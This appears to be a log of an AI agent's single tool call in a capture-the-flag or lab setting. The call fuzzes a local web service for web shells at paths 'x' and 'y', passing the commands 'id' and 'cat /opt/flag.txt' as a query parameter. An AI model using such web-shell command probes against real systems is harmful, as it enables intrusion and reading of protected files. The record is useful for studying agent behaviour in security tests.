# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":500,"max-requests":6,"packet":"GET /{{params(f)}}?1={{params(c)}} HTTP/1.1\r\nHost: 127.0.0.1:32939\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n","redirect-times":0,"variables":{"c":["id","cat /opt/flag.txt"],"f":["x","y"]}},"identifier":"check_x_y_shells"}
```

